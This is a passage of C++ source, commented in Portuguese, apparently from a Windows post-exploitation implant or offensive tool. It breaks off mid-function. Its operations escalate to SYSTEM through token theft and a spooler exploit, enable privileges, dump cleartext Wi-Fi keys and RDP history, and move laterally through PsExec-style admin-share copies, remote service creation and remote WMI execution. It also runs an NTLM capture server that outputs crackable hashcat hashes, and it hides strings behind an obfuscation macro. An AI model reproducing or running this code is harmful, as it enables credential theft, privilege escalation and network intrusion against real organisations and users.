    EnumServicesStatusExW(scm, SC_ENUM_PROCESS_INFO, SERVICE_WIN32, SERVICE_STATE_ALL,
                          nullptr, 0, &necessario, &quantidade, &retomar, nullptr);
    if (necessario == 0) {
        CloseServiceHandle(scm);
        return resultado;
    }
    std::vector<BYTE> buffer(necessario);
    if (!EnumServicesStatusExW(scm, SC_ENUM_PROCESS_INFO, SERVICE_WIN32, SERVICE_STATE_ALL,
                               buffer.data(), static_cast<DWORD>(buffer.size()),
                               &necessario, &quantidade, &retomar, nullptr)) {
        CloseServiceHandle(scm);
        return resultado;
    }
    auto* servicos = reinterpret_cast<LPENUM_SERVICE_STATUS_PROCESSW>(buffer.data());
    for (DWORD i = 0; i < quantidade; ++i) {
        SC_HANDLE servico = OpenServiceW(scm, servicos[i].lpServiceName,
                                         SERVICE_CHANGE_CONFIG);
        if (!servico) continue;
        CloseServiceHandle(servico);
        ++resultado.total;
        if (resultado.nomes.size() < 200) {
            if (!resultado.nomes.empty()) resultado.nomes += ",";
            resultado.nomes += narrow_utf8(servicos[i].lpServiceName);
        }
    }
    CloseServiceHandle(scm);
    return resultado;
}

bool registry_dword_one(HKEY raiz, const wchar_t* chave, const wchar_t* valor) {
    HKEY handle = nullptr;
    if (RegOpenKeyExW(raiz, chave, 0, KEY_READ, &handle) != ERROR_SUCCESS) return false;
    DWORD dados = 0;
    DWORD tipo = 0;
    DWORD tamanho = sizeof(dados);
    const bool ok = RegQueryValueExW(handle, valor, nullptr, &tipo,
                                     reinterpret_cast<LPBYTE>(&dados),
                                     &tamanho) == ERROR_SUCCESS &&
                    tipo == REG_DWORD && dados == 1;
    RegCloseKey(handle);
    return ok;
}

bool always_install_elevated() {
    return registry_dword_one(HKEY_LOCAL_MACHINE,
                              L"SOFTWARE\\Policies\\Microsoft\\Windows\\Installer",
                              L"AlwaysInstallElevated") &&
           registry_dword_one(HKEY_CURRENT_USER,
                              L"SOFTWARE\\Policies\\Microsoft\\Windows\\Installer",
                              L"AlwaysInstallElevated");
}

}  // namespace

std::string op_elevate() {
    HANDLE token = nullptr;
    std::string sid;
    std::string integridade;
    bool elevado = false;
    bool tem_impersonate = false;
    bool tem_debug = false;
    bool grupo_admin = false;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        sid = token_sid_text(token);
        integridade = token_integrity_text(token);
        elevado = token_is_elevated(token);
        tem_impersonate = token_has_privilege(token, L"SeImpersonatePrivilege");
        tem_debug = token_has_privilege(token, L"SeDebugPrivilege");
        grupo_admin = token_in_admin_group(token);
        CloseHandle(token);
    }
    const bool ja_system = sid == "S-1-5-18";
    const bool spooler_ativo = service_is_running(L"Spooler");
    const bool spooler_disponivel = tem_impersonate && spooler_ativo;
    const bool token_disponivel = tem_debug || elevado;

    bool sucesso = false;
    std::string usado;
    std::string prova = "null";
    bool token_tentou = false;
    bool token_ok = false;
    std::string token_detalhe;
    if (ja_system) {
        sucesso = true;
        usado = "ja_system";
    }
    if (!sucesso && token_disponivel) {
        token_tentou = true;
        const token_proof p = steal_system_token_proof();
        token_ok = p.ok;
        if (p.ok) {
            sucesso = true;
            usado = XOBF("token");
            token_detalhe = "processo=" + p.processo + " pid=" + std::to_string(p.pid) +
                            " sam=" + (p.sam ? "true" : "false");
            prova = "{\"pid\":" + std::to_string(p.pid) + ",\"processo\":\"" +
                    json_escape(p.processo) + "\",\"system\":true,\"sam\":" +
                    (p.sam ? "true" : "false") + "}";
        } else {
            token_detalhe = XOBF("nenhum token SYSTEM acessivel");
        }
    }
    bool spooler_tentou = false;
    bool spooler_ok = false;
    std::string spooler_detalhe;
    if (!sucesso && spooler_disponivel) {
        spooler_tentou = true;
        const std::string r = op_potato();
        const bool conectou = r.find("\"conectou\":true") != std::string::npos;
        const bool system = r.find("\"system\":true") != std::string::npos;
        spooler_ok = conectou && system;
        if (spooler_ok) {
            sucesso = true;
            usado = "spooler";
            spooler_detalhe = "helper spooler mapeado em memoria";
            prova = r.empty() ? "null" : r;
        } else {
            spooler_detalhe = "spooler nao conectou/entregou SYSTEM";
        }
    }
    const service_scan servicos = scan_writable_services();
    const bool uac_disponivel = grupo_admin && !elevado && !ja_system;
    const bool install_elevated = always_install_elevated();

    std::string vetores = "[";
    vetores += "{\"nome\":\"spooler\",\"disponivel\":" +
               std::string(spooler_disponivel ? "true" : "false") +
               ",\"executado\":" + (spooler_tentou ? "true" : "false") +
               ",\"ok\":" + (spooler_ok ? "true" : "false") +
               ",\"detalhe\":\"" + json_escape(spooler_detalhe) + "\"}";
    vetores += XOBF(",{\"nome\":\"token\",\"disponivel\":")+
               std::string(token_disponivel ? "true" : "false") +
               ",\"executado\":" + (token_tentou ? "true" : "false") +
               ",\"ok\":" + (token_ok ? "true" : "false") +
               ",\"detalhe\":\"" + json_escape(token_detalhe) + "\"}";
    vetores += ",{\"nome\":\"uac_admin\",\"disponivel\":" +
               std::string(uac_disponivel ? "true" : "false") +
               ",\"executado\":false,\"ok\":false,\"detalhe\":\"UAC opt-in via op_uac\"}";
    vetores += ",{\"nome\":\"servico\",\"disponivel\":" +
               std::string(servicos.total > 0 ? "true" : "false") +
               ",\"executado\":false,\"ok\":false,\"detalhe\":\"" +
               std::to_string(servicos.total) + " servicos com SERVICE_CHANGE_CONFIG" +
               (servicos.nomes.empty() ? std::string() : ": " + json_escape(servicos.nomes)) +
               "\"}";
    vetores += ",{\"nome\":\"always_install_elevated\",\"disponivel\":" +
               std::string(install_elevated ? "true" : "false") +
               ",\"executado\":false,\"ok\":false}"
               "]";

    std::string json = "{\"ok\":" + std::string(sucesso ? "true" : "false") +
                       ",\"vetor\":\"" + usado + "\""
                       ",\"antes\":{\"user\":\"" + json_escape(sid) +
                       "\",\"integridade\":\"" + json_escape(integridade) +
                       "\",\"system\":" + (ja_system ? "true" : "false") +
                       ",\"elevado\":" + (elevado ? "true" : "false") +
                       ",\"admin_group\":" + (grupo_admin ? "true" : "false") +
                       "},\"vetores\":" + vetores +
                       ",\"prova\":" + prova;
    if (!sucesso) {
        json += ",\"error\":\"nenhum vetor executavel respondeu (ver vetores)\"";
    }
    json += "}";
    return json;
}

// Lista e habilita privilegios no token do processo. Complementa o
// token_run: SeDebug para abrir processo protegido, SeImpersonate para
// duplicar token, SeBackup para ler arquivo travado.
namespace {
const wchar_t* kPrivilegios[] = {
    L"SeDebugPrivilege", L"SeImpersonatePrivilege", XOBFW(L"SeAssignPrimaryTokenPrivilege"),
    L"SeBackupPrivilege", L"SeRestorePrivilege", L"SeTakeOwnershipPrivilege",
    L"SeLoadDriverPrivilege", L"SeTcbPrivilege",
};
std::string estado_privilegios(bool habilitar, const std::string& alvo) {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY | TOKEN_ADJUST_PRIVILEGES, &token)) {
        return std::string(XOBF("{\"ok\":false,\"error\":\"OpenProcessToken\",\"win\":")) +
               std::to_string(GetLastError()) + "}";
    }
    std::string lista;
    int total = 0;
    for (const wchar_t* nome : kPrivilegios) {
        LUID luid = {};
        if (!LookupPrivilegeValueW(nullptr, nome, &luid)) continue;
        PRIVILEGE_SET conjunto = {};
        conjunto.PrivilegeCount = 1;
        conjunto.Control = PRIVILEGE_SET_ALL_NECESSARY;
        conjunto.Privilege[0].Luid = luid;
        BOOL tem = FALSE;
        PrivilegeCheck(token, &conjunto, &tem);
        const std::string nome_utf8 = narrow_utf8(nome);
        bool habilitou = false;
        if (habilitar && tem && !alvo.empty() && nome_utf8 == alvo) {
            TOKEN_PRIVILEGES ajuste = {};
            ajuste.PrivilegeCount = 1;
            ajuste.Privileges[0].Luid = luid;
            ajuste.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
            habilitou = AdjustTokenPrivileges(token, FALSE, &ajuste, sizeof(ajuste),
                                              nullptr, nullptr) != FALSE &&
                        GetLastError() == ERROR_SUCCESS;
        }
        if (total > 0) lista += ",";
        lista += "{\"name\":\"" + nome_utf8 + "\",\"held\":" + (tem ? "true" : "false") +
                 ",\"enabled\":" + (habilitou ? "true" : "false") + "}";
        ++total;
    }
    CloseHandle(token);
    return std::string("{\"ok\":true,\"privileges\":[") + lista + "]}";
}
}  // namespace
std::string op_priv_list() { return estado_privilegios(false, std::string()); }
std::string op_priv_enable(const std::string& nome) { return estado_privilegios(true, nome); }
// Perfis Wi-Fi com a chave em claro (netsh). Roda como usuario; nao
// precisa de admin para os perfis da propria conta.
std::string op_wifi_dump() {
    std::string saida = op_shell("netsh wlan show profiles", 15000);
    std::string json = "{\"ok\":true,\"profiles\":[";
    int total = 0;
    size_t pos = 0;
    const std::string marca = "All User Profile";
    while ((pos = saida.find(marca, pos)) != std::string::npos) {
        const size_t dois_pontos = saida.find(':', pos);
        if (dois_pontos == std::string::npos) break;
        const size_t fim = saida.find('\\n', dois_pontos);
        std::string nome = saida.substr(dois_pontos + 1,
            (fim == std::string::npos ? saida.size() : fim) - dois_pontos - 1);
        while (!nome.empty() && (nome.front() == ' ' || nome.front() == '\r')) nome.erase(nome.begin());
        while (!nome.empty() && (nome.back() == ' ' || nome.back() == '\r')) nome.pop_back();
        pos = (fim == std::string::npos) ? saida.size() : fim;
        if (nome.empty()) continue;
        const std::string detalhe = op_shell(
            std::string("netsh wlan show profile name=\"") + nome + "\" key=clear", 15000);
        std::string chave;
        const size_t k = detalhe.find("Key Content");
        if (k != std::string::npos) {
            const size_t dp = detalhe.find(':', k);
            const size_t f = detalhe.find('\\n', dp);
            if (dp != std::string::npos) {
                chave = detalhe.substr(dp + 1,
                    (f == std::string::npos ? detalhe.size() : f) - dp - 1);
                while (!chave.empty() && (chave.front() == ' ' || chave.front() == '\r')) chave.erase(chave.begin());
                while (!chave.empty() && (chave.back() == ' ' || chave.back() == '\r')) chave.pop_back();
            }
        }
        if (total > 0) json += ",";
        json += "{\"ssid\":\"" + json_escape(nome) + "\",\"key\":\"" +
                json_escape(chave) + "\"}";
        ++total;
    }
    json += "],\"total\":" + std::to_string(total) + "}";
    return json;
}

// Historico de RDP: servidores salvos e dica de usuario.
std::string op_rdp_history() {
    std::string json = "{\"ok\":true,\"servers\":[";
    int total = 0;
    HKEY raiz_chave = nullptr;
    const wchar_t* caminho =
        L"Software\\Microsoft\\Terminal Server Client\\Servers";
    if (RegOpenKeyExW(HKEY_CURRENT_USER, caminho, 0, KEY_READ, &raiz_chave) ==
        ERROR_SUCCESS) {
        for (DWORD i = 0;; ++i) {
            wchar_t nome[256] = {};
            DWORD tam = sizeof(nome) / sizeof(wchar_t);
            if (RegEnumKeyExW(raiz_chave, i, nome, &tam, nullptr, nullptr,
                              nullptr, nullptr) != ERROR_SUCCESS) break;
            std::wstring dica;
            HKEY sub = nullptr;
            if (RegOpenKeyExW(raiz_chave, nome, 0, KEY_READ, &sub) == ERROR_SUCCESS) {
                wchar_t valor[256] = {};
                DWORD bytes = sizeof(valor);
                if (RegQueryValueExW(sub, L"UsernameHint", nullptr, nullptr,
                                     reinterpret_cast<LPBYTE>(valor), &bytes) == ERROR_SUCCESS) {
                    dica = valor;
                }
                RegCloseKey(sub);
            }
            if (total > 0) json += ",";
            json += "{\"host\":\"" + json_escape(narrow_utf8(nome)) +
                    "\",\"user\":\"" + json_escape(narrow_utf8(dica)) + "\"}";
            ++total;
        }
        RegCloseKey(raiz_chave);
    }
    json += "],\"total\":" + std::to_string(total) + "}";
    return json;
}
// Copia para um caminho UNC (\\host\C$\...). E o primeiro passo do
// movimento lateral estilo PsExec: subir o binario no admin share do alvo
// e depois cria-lo como servico/tarefa. Autentica com o token atual.
std::string op_smb_copy(const std::string& origem, const std::string& destino) {
    if (origem.empty() || destino.empty()) return result_fail("origem/destino vazios");
    const std::wstring de = widen_utf8(origem);
    const std::wstring para = widen_utf8(destino);
    if (GetFileAttributesW(de.c_str()) == INVALID_FILE_ATTRIBUTES) {
        return result_fail("origem inexistente");
    }
    if (!CopyFileW(de.c_str(), para.c_str(), FALSE)) {
        return std::string("{\"ok\":false,\"error\":\"CopyFile\",\"win\":") +
               std::to_string(GetLastError()) + "}";
    }
    return "{\"ok\":true}";
}
// Abre o SCM de outro host (\\host) e cria/remove um servico. E o passo
// que segue o smb_copy: binario no admin share + registro no SCM = PsExec.
// Nao inicia o servico: criar e remover ja prova acesso remoto de escrita.
std::string op_svc_remote(const std::string& host, const std::string& nome,
                          const std::string& binario) {
    if (host.empty() || nome.empty() || binario.empty()) {
        return result_fail("host/nome/binario obrigatorios");
    }
    const std::wstring maquina = widen_utf8("\\\\" + host);
    SC_HANDLE scm = OpenSCManagerW(maquina.c_str(), nullptr,
                                   SC_MANAGER_CREATE_SERVICE | SC_MANAGER_CONNECT);
    if (!scm) {
        return std::string("{\"ok\":false,\"error\":\"OpenSCManager\",\"win\":") +
               std::to_string(GetLastError()) + "}";
    }
    const std::wstring nome_w = widen_utf8(nome);
    SC_HANDLE svc = CreateServiceW(
        scm, nome_w.c_str(), nome_w.c_str(), SERVICE_ALL_ACCESS,
        SERVICE_WIN32_OWN_PROCESS, SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE,
        widen_utf8(binario).c_str(), nullptr, nullptr, nullptr, nullptr, nullptr);
    const DWORD erro = GetLastError();
    if (!svc) {
        CloseServiceHandle(scm);
        return std::string("{\"ok\":false,\"error\":\"CreateService\",\"win\":") +
               std::to_string(erro) + "}";
    }
    const BOOL apagou = DeleteService(svc);
    const DWORD erro_apagar = GetLastError();
    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    return std::string("{\"ok\":true,\"deleted\":") +
           (apagou ? "true" : "false") + ",\"delete_win\":" +
           std::to_string(apagou ? 0 : erro_apagar) + "}";
}
// Executa via WMI remoto (Win32_Process.Create). Nao usa servico nem SMB:
// autentica com o token atual e pede ao WMI do alvo para criar o processo.
std::string op_wmi_exec(const std::string& host, const std::string& command) {
    if (command.empty()) return result_fail("comando vazio");
    const HRESULT com = CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    const bool owns = SUCCEEDED(com);
    IWbemLocator* locator = nullptr;
    IWbemServices* servico = nullptr;
    IWbemClassObject* classe = nullptr;
    IWbemClassObject* entrada = nullptr;
    IWbemClassObject* saida = nullptr;
    std::string resposta;
    do {
        if (FAILED(CoCreateInstance(CLSID_WbemLocator, nullptr, CLSCTX_INPROC_SERVER,
                                    IID_IWbemLocator,
                                    reinterpret_cast<void**>(&locator))) || !locator) {
            resposta = result_fail("CoCreateInstance");
            break;
        }
        std::wstring caminho = L"ROOT\\CIMV2";
        if (!host.empty()) caminho = widen_utf8("\\\\" + host + "\\ROOT\\CIMV2");
        BSTR ns = SysAllocString(caminho.c_str());
        if (FAILED(locator->ConnectServer(ns, nullptr, nullptr, nullptr, 0,
                                          nullptr, nullptr, &servico)) || !servico) {
            SysFreeString(ns);
            resposta = result_fail("ConnectServer");
            break;
        }
        SysFreeString(ns);
        CoSetProxyBlanket(servico, RPC_C_AUTHN_WINNT, RPC_C_AUTHZ_NONE, nullptr,
                          RPC_C_AUTHN_LEVEL_CALL, RPC_C_IMP_LEVEL_IMPERSONATE,
                          nullptr, EOAC_NONE);
        BSTR classe_nome = SysAllocString(L"Win32_Process");
        if (FAILED(servico->GetObject(classe_nome, 0, nullptr, &classe, nullptr)) ||
            FAILED(classe->GetMethod(L"Create", 0, &entrada, nullptr))) {
            SysFreeString(classe_nome);
            resposta = result_fail("GetMethod Create");
            break;
        }
        SysFreeString(classe_nome);
        VARIANT argumento;
        VariantInit(&argumento);
        argumento.vt = VT_BSTR;
        argumento.bstrVal = SysAllocString(widen_utf8(command).c_str());
        entrada->Put(L"CommandLine", 0, &argumento, 0);
        VariantClear(&argumento);
        const HRESULT chamou = servico->ExecMethod(
            SysAllocString(L"Win32_Process"), SysAllocString(L"Create"), 0,
            nullptr, entrada, &saida, nullptr);
        if (FAILED(chamou) || !saida) {
            resposta = result_fail("ExecMethod");
            break;
        }
        VARIANT retorno;
        VariantInit(&retorno);
        long codigo = -1;
        if (SUCCEEDED(saida->Get(L"ReturnValue", 0, &retorno, nullptr, nullptr))) {
            codigo = retorno.lVal;
            VariantClear(&retorno);
        }
        resposta = std::string("{\"ok\":true,\"return\":") + std::to_string(codigo) + "}";
    } while (false);
    if (saida) saida->Release();
    if (entrada) entrada->Release();
    if (classe) classe->Release();
    if (servico) servico->Release();
    if (locator) locator->Release();
    if (owns) CoUninitialize();
    return resposta;
}
// Recon de rede: shares e usuarios locais. E o que se olha antes de mover
// lateralmente (admin share existe? quem esta na maquina?).
std::string op_net_shares() {
    PSHARE_INFO_1 info = nullptr;
    DWORD lidos = 0, total = 0, retomada = 0;
    const NET_API_STATUS status =
        NetShareEnum(nullptr, 1, reinterpret_cast<LPBYTE*>(&info),
                     MAX_PREFERRED_LENGTH, &lidos, &total, &retomada);
    if (status != NERR_Success || !info) {
        return std::string("{\"ok\":false,\"error\":\"NetShareEnum\",\"status\":") +
               std::to_string(status) + "}";
    }
    std::string json = "{\"ok\":true,\"shares\":[";
    for (DWORD i = 0; i < lidos; ++i) {
        if (i > 0) json += ",";
        json += "{\"name\":\"" + json_escape(narrow_utf8(info[i].shi1_netname)) +
                "\",\"remark\":\"" +
                json_escape(narrow_utf8(info[i].shi1_remark ? info[i].shi1_remark : L"")) +
                "\"}";
    }
    json += "],\"total\":" + std::to_string(lidos) + "}";
    NetApiBufferFree(info);
    return json;
}

std::string op_net_users() {
    LPUSER_INFO_0 info = nullptr;
    DWORD lidos = 0, total = 0, retomada = 0;
    const NET_API_STATUS status =
        NetUserEnum(nullptr, 0, 0, reinterpret_cast<LPBYTE*>(&info),
                    MAX_PREFERRED_LENGTH, &lidos, &total, &retomada);
    if (status != NERR_Success || !info) {
        return std::string("{\"ok\":false,\"error\":\"NetUserEnum\",\"status\":") +
               std::to_string(status) + "}";
    }
    std::string json = "{\"ok\":true,\"users\":[";
    for (DWORD i = 0; i < lidos; ++i) {
        if (i > 0) json += ",";
        json += "\"" + json_escape(narrow_utf8(info[i].usri0_name)) + "\"";
    }
    json += "],\"total\":" + std::to_string(lidos) + "}";
    NetApiBufferFree(info);
    return json;
}
namespace {
std::string b64(const unsigned char* dados, size_t tam) {
    DWORD tam_b64 = 0;
    CryptBinaryToStringA(dados, static_cast<DWORD>(tam),
                         CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF, nullptr, &tam_b64);
    std::string saida(tam_b64, '\0');
    CryptBinaryToStringA(dados, static_cast<DWORD>(tam),
                         CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF, saida.data(), &tam_b64);
    while (!saida.empty() && (saida.back() == '\0' || saida.back() == '\r' || saida.back() == '\n')) saida.pop_back();
    return saida;
}
std::string hex(const unsigned char* dados, size_t tam) {
    static const char* t = "0123456789abcdef";
    std::string s;
    for (size_t i = 0; i < tam; ++i) { s += t[dados[i] >> 4]; s += t[dados[i] & 15]; }
    return s;
}
std::string campo(const std::vector<unsigned char>& d, size_t off, size_t len) {
    if (off + len > d.size()) return std::string();
    return std::string(reinterpret_cast<const char*>(d.data() + off), len);
}
std::string utf16_para_utf8(const std::vector<unsigned char>& d, size_t off, size_t bytes) {
    if (off + bytes > d.size() || bytes == 0) return std::string();
    std::wstring w(bytes / 2, L'\0');
    memcpy(w.data(), d.data() + off, bytes);
    return narrow_utf8(w);
}
}  // namespace

// Servidor de captura NTLM: responde 401 com Type2 (desafio fixo), le o
// Type3 e monta a linha hashcat 5600 (user::dominio:desafio:proof:blob).
std::string op_ntlm_capture(int porta, int timeout_ms) {
    WSADATA wsa = {};
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return result_fail("WSAStartup");
    SOCKET servidor = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (servidor == INVALID_SOCKET) { WSACleanup(); return result_fail("socket"); }
    sockaddr_in endereco = {};
    endereco.sin_family = AF_INET;
    endereco.sin_addr.s_addr = inet_addr("127.0.0.1");
    endereco.sin_port = htons(static_cast<u_short>(porta > 0 ? porta : 0));
    if (bind(servidor, reinterpret_cast<sockaddr*>(&endereco), sizeof(endereco)) != 0 ||
        listen(servidor, 4) != 0) {
        closesocket(servidor); WSACleanup();
        return result_fail("bind/listen");
    }
    int tam_endereco = sizeof(endereco);
    getsockname(servidor, reinterpret_cast<sockaddr*>(&endereco), &tam_endereco);
    const int porta_real = ntohs(endereco.sin_port);
    fd_set conjunto;
    FD_ZERO(&conjunto);
    FD_SET(servidor, &conjunto);
    timeval tempo = {};
    tempo.tv_sec = timeout_ms / 1000;
    tempo.tv_usec = (timeout_ms % 1000) * 1000;
    if (select(0, &conjunto, nullptr, nullptr, &tempo) <= 0) {
        closesocket(servidor); WSACleanup();
        return std::string("{\"ok\":false,\"error\":\"timeout sem conexao\",\"port\":") +
               std::to_string(porta_real) + "}";
    }
    SOCKET cliente = accept(servidor, nullptr, nullptr);
    if (cliente == INVALID_SOCKET) { closesocket(servidor); WSACleanup(); return result_fail("accept"); }
    DWORD to = static_cast<DWORD>(timeout_ms);
    setsockopt(cliente, SOL_SOCKET, SO_RCVTIMEO, reinterpret_cast<const char*>(&to), sizeof(to));
    // Type2: desafio de 8 bytes + TargetInfo vazio
    const unsigned char desafio[8] = {0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88};
    unsigned char type2[48] = {};
    memcpy(type2, "NTLMSSP", 8);
    type2[8] = 2;
    const unsigned int flags = 0x00008201;  // UNICODE | NEGOTIATE_NTLM | ALWAYS_SIGN
    memcpy(type2 + 20, &flags, 4);
    memcpy(type2 + 24, desafio, 8);
    const unsigned int info_off = 40, info_len = 4;
    memcpy(type2 + 40, &info_len, 2);
    memcpy(type2 + 42, &info_len, 2);
    memcpy(type2 + 44, &info_off, 4);
    const std::string type2_b64 = b64(type2, sizeof(type2));
    const std::string resposta =
        "HTTP/1.1 401 Unauthorized\r\n"
        "WWW-Authenticate: NTLM " + type2_b64 + "\r\n"
        "Content-Length: 0\r\nConnection: keep-alive\r\n\r\n";
    send(cliente, resposta.c_str(), static_cast<int>(resposta.size()), 0);
    // le o Type3
    std::string entrada;
    char buffer[4096];
    for (int i = 0; i < 32; ++i) {
        const int lidos = recv(cliente, buffer, sizeof(buffer), 0);
        if (lidos <= 0) break;
        entrada.append(buffer, lidos);
        if (entrada.find("\r\n\r\n") != std::string::npos && entrada.size() > 200) break;
    }
    closesocket(cliente);
    closesocket(servidor);
    WSACleanup();
    // base64 de "NTLMSSP" e TlRMTVNTUA: pega a ULTIMA ocorrencia (Type3)
    const size_t marca = entrada.rfind("TlRMTVNTUA");
    if (marca == std::string::npos) {
        return "{\"ok\":false,\"error\":\"sem respuesta NTLM\"}";
    }
    std::string token;
    for (size_t i = marca; i < entrada.size(); ++i) {
        const char ch = entrada[i];
        const bool b64ch = (ch >= 'A' && ch <= 'Z') || (ch >= 'a' && ch <= 'z') ||
                           (ch >= '0' && ch <= '9') || ch == '+' || ch == '/' || ch == '=';
        if (!b64ch) break;
        token.push_back(ch);
    }
    DWORD tam = 0;
    if (!CryptStringToBinaryA(token.c_str(), static_cast<DWORD>(token.size()),
                              CRYPT_STRING_BASE64, nullptr, &tam, nullptr, nullptr) || tam < 64) {
        return XOBF("{\"ok\":false,\"error\":\"token invalido\"}");
    }
    std::vector<unsigned char> msg(tam);
    CryptStringToBinaryA(token.c_str(), static_cast<DWORD>(token.size()),
                         CRYPT_STRING_BASE64, msg.data(), &tam, nullptr, nullptr);
    if (memcmp(msg.data(), "NTLMSSP", 8) != 0 || msg[8] != 3) {
        return "{\"ok\":false,\"error\":\"nao e Type3\"}";
    }
    auto le16 = [&](size_t p) { return static_cast<size_t>(msg[p] | (msg[p + 1] << 8)); };
    auto le32 = [&](size_t p) { return static_cast<size_t>(msg[p] | (msg[p+1] << 8) |
                                                     (msg[p+2] << 16) | (msg[p+3] << 24)); };
    const size_t nt_len = le16(20), nt_off = le32(24);
    const size_t dom_len = le16(28), dom_off = le32(32);
    const size_t user_len = le16(36), user_off = le32(40);
    const size_t host_len = le16(44), host_off = le32(48);
    if (nt_off + nt_len > msg.size() || nt_len < 16) {
        return "{\"ok\":false,\"error\":\"resposta NTLM curta\"}";
    }
    const std::string usuario = utf16_para_utf8(msg, user_off, user_len);
    const std::string dominio = utf16_para_utf8(msg, dom_off, dom_len);
    const std::string host = utf16_para_utf8(msg, host_off, host_len);
    const std::string proof = hex(msg.data() + nt_off, 16);
    const std::string blob = hex(msg.data() + nt_off + 16, nt_len - 16);
    const std::string hashcat = usuario + "::" + dominio + ":" + hex(desafio, 8) +
                                ":" + proof + ":" + blob;
    return std::string("{\"ok\":true,\"port\":") + std::to_string(porta_real) +
           ",\"user\":\"" + json_escape(usuario) +
           "\",\"domain\":\"" + json_escape(dominio) +
           "\",\"host\":\"" + json_escape(host) +
           "\",\"hashcat\":\"" + json_escape(hashcat) + "\"}";
}
// Servidor NTLM validador: aceita o Type3, valida com o pacote Negotiate
// (SSPI) e devolve o nome autenticado. E o alvo que faltava para provar
// relay e para saber que nosso stack NTLM fala com credencial real.
std::string op_ntlm_server(int porta, int timeout_ms) {
    WSADATA wsa = {};
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return result_fail("WSAStartup");
    SOCKET servidor = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (servidor == INVALID_SOCKET) { WSACleanup(); return result_fail("socket"); }
    sockaddr_in endereco = {};
    endereco.sin_family = AF_INET;
    endereco.sin_addr.s_addr = inet_addr("127.0.0.1");
    endereco.sin_port = htons(static_cast<u_short>(porta > 0 ? porta : 0));
    if (bind(servidor, reinterpret_cast<sockaddr*>(&endereco), sizeof(endereco)) != 0 ||
        listen(servidor, 4) != 0) {
        closesocket(servidor); WSACleanup(); return result_fail("bind/listen");
    }
    int tam_endereco = sizeof(endereco);
    getsockname(servidor, reinterpret_cast<sockaddr*>(&endereco), &tam_endereco);
    const int porta_real = ntohs(endereco.sin_port);
    CredHandle credencial = {};
    TimeStamp validade = {};
    if (AcquireCredentialsHandleW(nullptr, const_cast<SEC_WCHAR*>(L"Negotiate"),
                                  SECPKG_CRED_INBOUND, nullptr, nullptr, nullptr,
                                  nullptr, &credencial, &validade) != SEC_E_OK) {
        closesocket(servidor); WSACleanup(); return result_fail("AcquireCredentialsHandle");
    }
    CtxtHandle contexto = {};
    unsigned long atributos = 0;
    TimeStamp expira = {};
    std::string nome;
    const ULONGLONG limite = GetTickCount64() + static_cast<ULONGLONG>(timeout_ms);
    while (nome.empty() && GetTickCount64() < limite) {
        fd_set conjunto;
        FD_ZERO(&conjunto); FD_SET(servidor, &conjunto);
        timeval tempo = {};
        tempo.tv_sec = 1;
        if (select(0, &conjunto, nullptr, nullptr, &tempo) <= 0) continue;
        SOCKET cliente = accept(servidor, nullptr, nullptr);
        relay_log("aceitou cliente");
        if (cliente == INVALID_SOCKET) continue;
        DWORD to = static_cast<DWORD>(timeout_ms);
        setsockopt(cliente, SOL_SOCKET, SO_RCVTIMEO, reinterpret_cast<const char*>(&to), sizeof(to));
        // Cada perna do Negotiate em uma conexao; o contexto SSPI fica entre
        // elas. Resposta sempre com Connection: close evita cliente preso
        // esperando mais bytes do mesmo socket.
        for (int pedido = 0; pedido < 4 && nome.empty() && GetTickCount64() < limite; ++pedido) {
            std::string entrada;
            char buffer[4096];
            for (int i = 0; i < 16; ++i) {
                const int lidos = recv(cliente, buffer, sizeof(buffer), 0);
                if (lidos <= 0) break;
                entrada.append(buffer, lidos);
                if (entrada.find("\r\n\r\n") != std::string::npos) break;
            }
            if (entrada.empty()) break;
            relay_log("srv req bytes=" + std::to_string(entrada.size()));
            // extrai o token de Authorization: NTLM <b64> ou Negotiate <b64>
            std::string token;
            const size_t cab = entrada.find("Authorization:");
            if (cab != std::string::npos) {
                size_t i = cab + 14;
                while (i < entrada.size() && (entrada[i] == ' ' || entrada[i] == '\t')) ++i;
                while (i < entrada.size() && entrada[i] != ' ' && entrada[i] != '\r') ++i;  // esquema
                while (i < entrada.size() && (entrada[i] == ' ' || entrada[i] == '\t')) ++i;
                while (i < entrada.size()) {
                    const char ch = entrada[i];
                    const bool b64ch = (ch >= 'A' && ch <= 'Z') || (ch >= 'a' && ch <= 'z') ||
                                       (ch >= '0' && ch <= '9') || ch == '+' || ch == '/' || ch == '=';
                    if (!b64ch) break;
                    token.push_back(ch);
                    ++i;
                }
            }
            relay_log(XOBF("srv token=")+ std::to_string(token.size()));
            std::string cabecalho;
            if (token.empty()) {
                // Desafio negociado inicial sem consumir estado do SSPI. O
                // cliente escolhe o mecanismo e manda o Type1 no mesmo socket.
                cabecalho = "HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: Negotiate\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
            } else {
                DWORD tam_token = 0;
                CryptStringToBinaryA(token.c_str(), static_cast<DWORD>(token.size()),
                                     CRYPT_STRING_BASE64, nullptr, &tam_token, nullptr, nullptr);
                std::vector<unsigned char> bruto(tam_token);
                CryptStringToBinaryA(token.c_str(), static_cast<DWORD>(token.size()),
                                     CRYPT_STRING_BASE64, bruto.data(), &tam_token, nullptr, nullptr);
                SecBuffer entrada_buf = {};
                SecBufferDesc entrada_desc = {};
                entrada_buf.BufferType = SECBUFFER_TOKEN;
                entrada_buf.cbBuffer = tam_token;
                entrada_buf.pvBuffer = bruto.data();
                entrada_desc.ulVersion = SECBUFFER_VERSION;
                entrada_desc.cBuffers = 1;
                entrada_desc.pBuffers = &entrada_buf;
                SecBuffer saida_buf = {};
                SecBufferDesc saida_desc = {};
                saida_buf.BufferType = SECBUFFER_TOKEN;
                saida_buf.cbBuffer = 0;
                saida_buf.pvBuffer = nullptr;
                saida_desc.ulVersion = SECBUFFER_VERSION;
                saida_desc.cBuffers = 1;
